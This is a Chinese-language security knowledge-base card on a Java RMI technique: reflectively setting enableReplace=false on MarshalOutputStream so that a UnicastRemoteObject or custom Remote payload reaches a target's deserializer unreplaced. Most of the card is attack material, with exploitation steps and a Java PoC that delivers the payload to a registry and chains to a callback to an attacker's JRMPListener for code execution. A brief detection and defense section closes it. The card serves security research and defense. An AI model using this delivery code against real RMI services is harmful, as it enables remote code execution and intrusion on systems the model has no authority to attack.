---
id: web-java-rmi-marshal-enablereplace-disable-remote-object-delivery
title: RMI 投递 Remote 对象绕过 MarshalOutputStream.replaceObject 替换：反射置 enableReplace=false 让 UnicastRemoteObject/自定义 Remote 类原样进入目标反序列化
type: scenario
domain: web
path: web/java/rmi
technique: rmi-disable-enablereplace-remote-object-serialization
tags:
- java
- rmi
- jrmp
- serialization
- bypass
- enablereplace
- unicastremoteobject
- deserialization
- payload-delivery
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1002
  verified_at: '2026-11-22T02:19:48+08:00'
  notes: 已对照原文全文与关键图核对：writeObject0 enableReplace=true→replaceObject；UnicastRemoteObject 被 ObjectTable.getTarget.getStub 换成 Proxy（图17）、RMIConnectionImpl_Stub 原样（图18）、RemoteObjectInvocationHandler getTarget 为 null 原样（图20）、自定义 lala_remote 报 ClassNotFound 仍执行（图21）；反射置 enableReplace=false 与原文 946-953/1512-1514 行代码一致；ysomap RMIConnectWithUnicastRemoteObject 在 8u231 弹计算器（图35）、An Trinh 栈 UnicastRemoteObject.readObject→reexport→newServerSocket→ssf 代理 invoke→UnicastRef.invoke→executeCall（图34）与原文一致；8u241 readString/invokeRemoteMethod 两处修复使链失效与原文一致。图预算原因策略性只读 8/40 张（01,17,18,20,21,34,35,40），其余为调用栈/字段细节且正文已完整转录；worker 已读 18 张。dedup：候选均为 related/new，与 8u231 完整 ssf 回连链卡为原语 vs 整链关系，dedup_review 成立。原文未给本原语独立版本区间，未设 affected_versions。PoC 未执行
url: /docs/web/java/rmi/web-java-rmi-marshal-enablereplace-disable-remote-object-delivery/
draft: false
kb_aliases:
- enableReplace=false
- replaceObject 绕过
- MarshalOutputStream 替换
- UnicastRemoteObject 序列化投递
- 自定义 Remote 类投递
- ObjectTable.getTarget
---

## 一句话结论

RMI 客户端序列化时，`ObjectOutputStream.writeObject0` 在 `enableReplace=true` 时会调用 `MarshalOutputStream.replaceObject`：对「实现 `Remote` 但不是 `RemoteStub`」的对象用 `ObjectTable.getTarget(...).getStub()` 替换成 stub，导致精心构造的 `UnicastRemoteObject` 等 payload 到不了对端；用反射把 `call.getOutputStream()` 返回流对象的 `enableReplace` 字段置 `false` 再 `writeObject`，即可跳过替换、保留原始对象字节流，让任意 Remote 实现类进入目标的反序列化入口。

## 原理

- **替换发生在 writeObject0**：`java.io.ObjectOutputStream#writeObject0` 序列化前检查 `private boolean enableReplace`，为 true 时执行 `obj = replaceObject(obj)`；RMI 调用链里使用的是 `sun.rmi.server.MarshalOutputStream`，其重写的 `replaceObject` 逻辑为：
  ```java
  protected final Object replaceObject(Object var1) throws IOException {
      if (var1 instanceof Remote && !(var1 instanceof RemoteStub)) {
          Target var2 = ObjectTable.getTarget((Remote) var1);
          if (var2 != null) {
              return var2.getStub();   // 我们的对象被换成 stub
          }
      }
      return var1;
  }
  ```
- **不同类的实际结果**（原文调试对比）：
  - `UnicastRemoteObject`（Remote、非 RemoteStub，且导出后在 ObjectTable 有 Target）：被替换成 stub，原始对象/payload 丢失，攻击失败；
  - `RMIConnectionImpl_Stub`（继承 `RemoteStub`）：条件不成立，原样序列化；
  - `RemoteObjectInvocationHandler`（Remote、非 RemoteStub，但 `getTarget` 返回 null）：原样序列化，因此 ysoserial 用它做 bind payload 时**动态代理那一步其实可省**；
  - 自定义「实现 Remote + Serializable、未导出」的类（不在 ObjectTable）：`getTarget` 为 null，原样序列化——即使该类在目标 JVM 不存在，反序列化时仍会先还原其字段/触发 readObject 后才报 ClassNotFoundException，攻击依然成立。
- **禁用 enableReplace 为什么有效**：RMI 调用是攻击者自己构造的（`ref.newCall` 拿到的 `RemoteCall`，`getOutputStream()` 返回的就是 `MarshalOutputStream`），可以在写入 payload 前用反射把 `enableReplace` 置 false；这样 `writeObject0` 不再调用 `replaceObject`，`UnicastRemoteObject` 的完整字段（包括 `ssf` 动态代理）与 `RemoteObject.writeObject → ref.writeExternal` 的引用信息都会原样写入，目标反序列化时才能走到 `UnicastRemoteObject.readObject → reexport → TCPTransport.listen → ssf.createServerSocket` 这条链。
- **本质**：这是「RMI 客户端序列化层的对象替换」而不是反序列化过滤器问题——它决定 payload 能不能完整送达；JEP290 白名单只管目标端反序列化时放行哪些类，管不到发送端的替换逻辑。
- **原文验证**：在 8u231 上用 ysomap `RMIConnectWithUnicastRemoteObject`（内部即反射置 enableReplace=false 后投递 UnicastRemoteObject+ssf 代理）攻击成功弹出计算器；同源链在 8u241 因另外两处修复（readString 拒绝 Object、RemoteObjectInvocationHandler 校验 method 必须属于 Remote 接口）失效。

## 触发条件

- 攻击者能向目标 RMI 端点发起自构造的 JRMP 调用（自实现 bind/lookup/业务调用，能拿到 `RemoteCall` 并操作其输出流），而不是只能通过高层 Stub 的强类型方法传参。
- payload 是需要保留原样的 Remote 实现类（典型 `UnicastRemoteObject` 子类/实例，或目标不存在的自定义 Remote 类），且该类未继承 `RemoteStub`。
- 目标 JDK 的 `MarshalOutputStream` 仍按上述逻辑替换对象（8u241 之前均如此；本原语本身不随 JEP290 白名单变化）。
- 后续链条（如 UnicastRemoteObject.readObject → ssf 代理 → JRMP 回连）在目标版本上仍然可用。

## 利用步骤

1. 通过反射拿到目标 registry stub 的 `ref`、`interfaceHash`、`operations`。
2. `RemoteCall call = ref.newCall((RemoteObject) registry, operations, opnum, interfaceHash)`（bind=0/lookup=2 等按目标操作选择）。
3. `ObjectOutput out = call.getOutputStream();` 用反射把 `out` 的 `enableReplace` 字段设为 `false`（如 `ReflectionHelper.setFieldValue(out, "enableReplace", false)`）。
4. `out.writeObject(name); out.writeObject(payload);` —— payload 为 `UnicastRemoteObject`（ssf 字段设为 `RMIServerSocketFactory` 动态代理）或自定义 Remote 类。
5. `ref.invoke(call); ref.done(call);` 目标反序列化原始对象；若链条完整（如 ssf 代理指向攻击者 JRMPListener），即在其 `createServerSocket` 调用中回连并二次反序列化 gadget。
6. 若目标 8u141+ 的 registry 拒绝远程 bind/rebind（checkAccess），改用 lookup 分支或业务接口宽类型参数投递同一 payload。

## PoC

```java
// 原文/ysomap 思路：禁用替换后投递 UnicastRemoteObject（未在本机执行）
Registry registry = LocateRegistry.getRegistry(targetHost, targetPort);
Field refField = RemoteObject.class.getDeclaredField("ref"); refField.setAccessible(true);
UnicastRef stubRef = (UnicastRef) refField.get(registry);
Field opField = RegistryImpl_Stub.class.getDeclaredField("operations"); opField.setAccessible(true);
Operation[] ops = (Operation[]) opField.get(registry);

RemoteCall call = stubRef.newCall((RemoteObject) registry, ops, 0, 4905912898345647071L);
ObjectOutput out = call.getOutputStream();
Field enableReplace = ObjectOutputStream.class.getDeclaredField("enableReplace");
enableReplace.setAccessible(true);
enableReplace.setBoolean(out, false);         // 关键：禁止 MarshalOutputStream.replaceObject 替换
out.writeObject("pwn");
out.writeObject(payload);                     // UnicastRemoteObject（ssf=RMIServerSocketFactory 代理）或自定义 Remote 类
stubRef.invoke(call);
stubRef.done(call);
```

```text
# 未禁用替换时的现象：目标侧拿不到 payload（UnicastRemoteObject 已被换成 stub）
# 禁用后：目标反序列化原始对象，UnicastRemoteObject.readObject -> reexport -> TCPTransport.listen
#          -> ssf.createServerSocket（动态代理）-> UnicastRef.invoke -> 回连攻击者 JRMPListener
```

## 变体与关联

- 使用该原语的完整链：[[web-java-rmi-jep290-unicastremoteobject-rmiserver-socket-factory-jrmp-bypass]]（8u231~8u240，UnicastRemoteObject.ssf 动态代理回连 JRMP）；[[web-java-rmi-registry-lookup-checkaccess-jrmp-bypass]]（lookup + enableReplace=false 自实现调用）。
- 不需要本原语的替代 payload：`RMIConnectionImpl_Stub` 等 `RemoteStub` 子类原样序列化；`RemoteObjectInvocationHandler` 因 `getTarget` 返回 null 也无需禁用替换（[[web-java-rmi-jep290-bind-unicastref-dgc-jrmp-listener-bypass]]）。
- 自定义类的边界：实现 `Remote + Serializable`、不在目标 classpath 的自定义类同样可投递（原文 8u161 远程实测成功，报 ClassNotFoundException 但命令执行）。
- 关联修复：8u241 的 `readString`（拒绝在 String 位置反序列化 Object）与 `RemoteObjectInvocationHandler.invokeRemoteMethod` 的 method 必须属于 Remote 接口校验，使上述链整体失效——本原语只是必要条件之一。

## 检测与防御

- 检测：RMI/JRMP 流量中 bind/lookup 参数流出现 `UnicastRemoteObject`、`RMIServerSocketFactory` 动态代理、`sun.rmi.server.UnicastRef` 等类型；注册中心/服务端反序列化日志出现 `ClassNotFoundException`（自定义类）后紧跟异常 JRMP 出连；`ObjectOutputStream` 的 `enableReplace` 被反射修改属攻击侧行为，难以从网络直接看到，需结合出连与异常特征。
- 防御：升级到 8u241+；配置 `jdk.serialFilter` 白名单，拒绝 `UnicastRemoteObject`/`RMIServerSocketFactory`/`UnicastRef` 等非业务类；RMI 端口不暴露公网、限制出站 JRMP；移除 classpath 中不必要 gadget；Registry 写操作保持 checkAccess。
